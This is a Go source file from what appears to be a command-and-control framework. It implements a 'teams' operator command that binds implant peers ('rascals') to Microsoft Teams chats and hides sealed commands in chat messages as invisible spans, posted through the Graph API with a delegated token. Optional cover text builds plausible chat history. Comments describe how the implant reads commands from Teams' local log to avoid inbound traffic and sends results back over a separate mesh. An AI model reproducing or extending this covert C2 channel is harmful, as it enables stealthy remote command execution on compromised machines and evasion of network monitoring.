package main

import (
	"context"
	"fmt"
	"html"
	"os"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/lots"
	"internal/sync-mesh/pkg/teamsc2"
)

// teamsChats maps a rascal's mesh peer id to the Teams chat/thread id the
// operator injects covert commands into. It is populated by `teams-setup` and
// read by `teams-inject`. In-memory only: chat ids are not secrets, and re-
// running teams-setup after a restart is cheap.
var (
	teamsChatMu sync.Mutex
	teamsChats  = map[string]string{}
)

// runTeams is the unified `teams` command dispatcher (blueprint TEIL 4). The
// legacy `teams-setup` / `teams-inject` remain as top-level aliases for one
// release; `setup`/`inject` here call the same implementations.
//
//	teams setup  <peer> --chat <chatID>              bind a rascal peer to a chat
//	teams inject <peer> [--cover "text"] <cmd...>    covert sealed command (C2)
//	teams msg    (<peer>|--chat <id>) <text...>      benign, visible chat message
//	teams read   (<peer>|--chat <id>) [--limit N]    read recent messages (Graph)
//	teams list                                       show bound peer→chat bindings
func runTeams(args []string) (string, error) {
	if len(args) == 0 {
		return teamsUsage(), nil
	}
	sub, rest := args[0], args[1:]
	switch sub {
	case "setup":
		return runTeamsSetup(rest)
	case "inject":
		return runTeamsInject(rest)
	case "msg":
		return runTeamsMsg(rest)
	case "read":
		return runTeamsRead(rest)
	case "list":
		return teamsListChats(), nil
	case "-h", "--help", "help":
		return teamsUsage(), nil
	default:
		return "", fmt.Errorf("unknown teams subcommand %q (setup|inject|msg|read|list)", sub)
	}
}

func teamsUsage() string {
	return strings.Join([]string{
		"usage: teams <subcommand>",
		"  setup  <peer> --chat <chatID>             bind a rascal peer to a Teams chat",
		"  inject <peer> [--cover \"text\"] <cmd...>   covert sealed command (C2; result over mesh)",
		"  msg    (<peer>|--chat <id>) <text...>     benign visible chat message (needs $LOTS_TOKEN)",
		"  read   (<peer>|--chat <id>) [--limit N]   read recent messages — Graph call, NOT covert",
		"  list                                      show bound peer→chat bindings",
	}, "\n")
}

// teamsResolveChat resolves a chat id from args. An explicit "--chat <id>"
// anywhere wins and leaves all positionals as payload; otherwise the first
// positional token is a peer id whose bound chat (from `teams setup`) is used
// and the remaining positionals are payload.
func teamsResolveChat(args []string) (chatID string, payload []string, err error) {
	var pos []string
	for i := 0; i < len(args); i++ {
		if args[i] == "--chat" {
			if i+1 >= len(args) {
				return "", nil, fmt.Errorf("--chat needs a chat id")
			}
			chatID = args[i+1]
			i++
			continue
		}
		pos = append(pos, args[i])
	}
	if chatID != "" {
		return chatID, pos, nil
	}
	if len(pos) == 0 {
		return "", nil, fmt.Errorf("need a peer id or --chat <chatID>")
	}
	peer := pos[0]
	chatID = teamsGetChat(peer)
	if chatID == "" {
		return "", nil, fmt.Errorf("no Teams chat bound for %s — run: teams setup %s --chat <chatID>", peer, peer)
	}
	return chatID, pos[1:], nil
}

// runTeamsMsg posts a BENIGN, visible chat message (no sealed span, no C2). It
// is useful for building plausible chat history / cover before an inject, or
// for ordinary operator comms. Usage: teams msg (<peer>|--chat <id>) <text...>.
func runTeamsMsg(args []string) (string, error) {
	chatID, rest, err := teamsResolveChat(args)
	if err != nil {
		return "", err
	}
	text := strings.TrimSpace(strings.Join(rest, " "))
	if text == "" {
		return "", fmt.Errorf("usage: teams msg (<peer>|--chat <id>) <text...>")
	}
	token := os.Getenv("LOTS_TOKEN")
	if token == "" {
		return "", fmt.Errorf("LOTS_TOKEN not set — export the delegated Graph token first (never pass it on the command line)")
	}
	poster := lots.NewMSGraphBackend(token)
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()
	if err := poster.PostChatMessage(ctx, chatID, "<p>"+html.EscapeString(text)+"</p>"); err != nil {
		return "", err
	}
	return fmt.Sprintf("posted message to chat %s", chatID), nil
}

var teamsTagRE = regexp.MustCompile(`<[^>]*>`)

// teamsStripHTML renders an HTML chat body as plain, single-line text for the
// terminal (tags removed, entities decoded, whitespace collapsed).
func teamsStripHTML(s string) string {
	s = teamsTagRE.ReplaceAllString(s, "")
	s = html.UnescapeString(s)
	return strings.Join(strings.Fields(s), " ")
}

// runTeamsRead reads recent messages from a chat via Graph.
//
// OPSEC honesty: this is an ordinary operator→Graph API call, benign but NOT
// covert — the covert receive path is the rascal tailing Teams' local log.
// Usage: teams read (<peer>|--chat <id>) [--limit N].
func runTeamsRead(args []string) (string, error) {
	limit := 20
	var filtered []string
	for i := 0; i < len(args); i++ {
		if args[i] == "--limit" {
			if i+1 >= len(args) {
				return "", fmt.Errorf("--limit needs a number")
			}
			n, err := strconv.Atoi(args[i+1])
			if err != nil || n <= 0 {
				return "", fmt.Errorf("--limit must be a positive integer")
			}
			limit = n
			i++
			continue
		}
		filtered = append(filtered, args[i])
	}
	chatID, rest, err := teamsResolveChat(filtered)
	if err != nil {
		return "", err
	}
	if len(rest) > 0 {
		return "", fmt.Errorf("unexpected args after chat: %s", strings.Join(rest, " "))
	}
	token := os.Getenv("LOTS_TOKEN")
	if token == "" {
		return "", fmt.Errorf("LOTS_TOKEN not set — export the delegated Graph token first (never pass it on the command line)")
	}
	backend := lots.NewMSGraphBackend(token)
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()
	msgs, err := backend.ReadChatMessages(ctx, chatID, limit)
	if err != nil {
		return "", err
	}
	if len(msgs) == 0 {
		return fmt.Sprintf("chat %s: no messages", chatID), nil
	}
	var b strings.Builder
	fmt.Fprintf(&b, "chat %s — %d message(s):\n", chatID, len(msgs))
	for _, msg := range msgs {
		from := msg.From
		if from == "" {
			from = "(system/app)"
		}
		fmt.Fprintf(&b, "  [%s] %s: %s\n", msg.Created, from, teamsStripHTML(msg.Content))
	}
	return strings.TrimRight(b.String(), "\n"), nil
}

// teamsListChats shows the in-memory peer→chat bindings, sorted for stable output.
func teamsListChats() string {
	teamsChatMu.Lock()
	defer teamsChatMu.Unlock()
	if len(teamsChats) == 0 {
		return "no Teams chats bound (use: teams setup <peer> --chat <chatID>)"
	}
	peers := make([]string, 0, len(teamsChats))
	for p := range teamsChats {
		peers = append(peers, p)
	}
	sort.Strings(peers)
	var b strings.Builder
	b.WriteString("bound Teams chats:\n")
	for _, p := range peers {
		fmt.Fprintf(&b, "  %s → %s\n", p, teamsChats[p])
	}
	return strings.TrimRight(b.String(), "\n")
}

func teamsSetChat(peer, chatID string) {
	teamsChatMu.Lock()
	teamsChats[peer] = chatID
	teamsChatMu.Unlock()
}

func teamsGetChat(peer string) string {
	teamsChatMu.Lock()
	defer teamsChatMu.Unlock()
	return teamsChats[peer]
}

// runTeamsSetup binds a rascal peer to a Teams chat id so teams-inject knows
// where to post. Usage: teams-setup <peer> --chat <chatID>.
//
// Rest-gap: resolving a chat from a bare user email (--user) requires live Graph
// calls (user lookup + 1:1 chat creation) against the operator's own tenant and
// a delegated token; it is not implemented offline. Create/lookup the chat in
// the Teams client or Graph Explorer and pass its id with --chat.
func runTeamsSetup(args []string) (string, error) {
	if len(args) < 1 {
		return "", fmt.Errorf("usage: teams-setup <peer> --chat <chatID>")
	}
	peer := args[0]
	rest := args[1:]
	var chatID, user string
	for i := 0; i < len(rest); i++ {
		switch rest[i] {
		case "--chat":
			if i+1 >= len(rest) {
				return "", fmt.Errorf("--chat needs a chat id")
			}
			chatID = rest[i+1]
			i++
		case "--user":
			if i+1 >= len(rest) {
				return "", fmt.Errorf("--user needs an email")
			}
			user = rest[i+1]
			i++
		default:
			return "", fmt.Errorf("unknown arg %q", rest[i])
		}
	}
	if user != "" && chatID == "" {
		return "", fmt.Errorf("--user resolution is a live-tenant rest-gap (see teams-setup -h); create the 1:1 chat and pass --chat <id>")
	}
	if chatID == "" {
		return "", fmt.Errorf("usage: teams-setup <peer> --chat <chatID>")
	}
	teamsSetChat(peer, chatID)
	return fmt.Sprintf("bound peer %s → Teams chat %s", peer, chatID), nil
}

// runTeamsInject seals a command and posts it to the peer's bound Teams chat as
// an invisible span (ConvoC2-style). The rascal reads it from Teams' LOCAL log
// (zero inbound network traffic) and returns the result over the MESH — never
// Teams — correlated by the embedded CmdID. Secrets ($MESH_PSK, $LOTS_TOKEN)
// come from the environment, never argv.
//
// Usage: teams-inject <peer> [--cover "text"] <command...>
func runTeamsInject(args []string) (string, error) {
	if len(args) < 2 {
		return "", fmt.Errorf("usage: teams-inject <peer> [--cover \"text\"] <command...>")
	}
	peer := args[0]
	rest := args[1:]

	var cover string
	if len(rest) >= 2 && rest[0] == "--cover" {
		cover = rest[1]
		rest = rest[2:]
	}
	command := strings.Join(rest, " ")
	if command == "" {
		return "", fmt.Errorf("no command given")
	}

	chatID := teamsGetChat(peer)
	if chatID == "" {
		return "", fmt.Errorf("no Teams chat bound for %s — run: teams-setup %s --chat <chatID>", peer, peer)
	}

	psk := os.Getenv("MESH_PSK")
	if psk == "" {
		return "", fmt.Errorf("MESH_PSK not set — export the mesh PSK first")
	}
	token := os.Getenv("LOTS_TOKEN")
	if token == "" {
		return "", fmt.Errorf("LOTS_TOKEN not set — export the delegated Graph token first (never pass it on the command line)")
	}

	// The rascal returns the result to THIS operator over the mesh, so it needs
	// our mesh peer id. client.Send("id") reports the local node id.
	opID, err := client.Send("id")
	if err != nil {
		return "", fmt.Errorf("resolve operator id: %w", err)
	}
	if opID == "" {
		return "", fmt.Errorf("not signed in — cannot resolve operator mesh id")
	}

	cmdID := randCmdID()
	envelope := teamsc2.Command{OpID: opID, CmdID: cmdID, Cmd: command}

	poster := lots.NewMSGraphBackend(token)
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	if err := teamsc2.Inject(ctx, poster, chatID, cover, envelope, psk); err != nil {
		return "", err
	}

	// Register so `queue` shows it and the mesh result correlates by cmdID.
	commandQueue.register(cmdID, command, peer, "teams")
	if auditLog != nil {
		auditLog.Log(audit.EventCommandSent, peer, "teams-inject "+command, "cmd="+cmdID)
	}

	// The command lands in Teams' log on the next poll (rascal --teams-poll),
	// executes, and the result returns over the mesh. Wait generously.
	resp, err := client.WaitAsync(cmdID, 90*time.Second)
	if err != nil {
		return fmt.Sprintf("injected cmd %s into chat %s (no result within timeout — rascal may poll slower; check `queue`)", cmdID, chatID), nil
	}
	return resp, nil
}
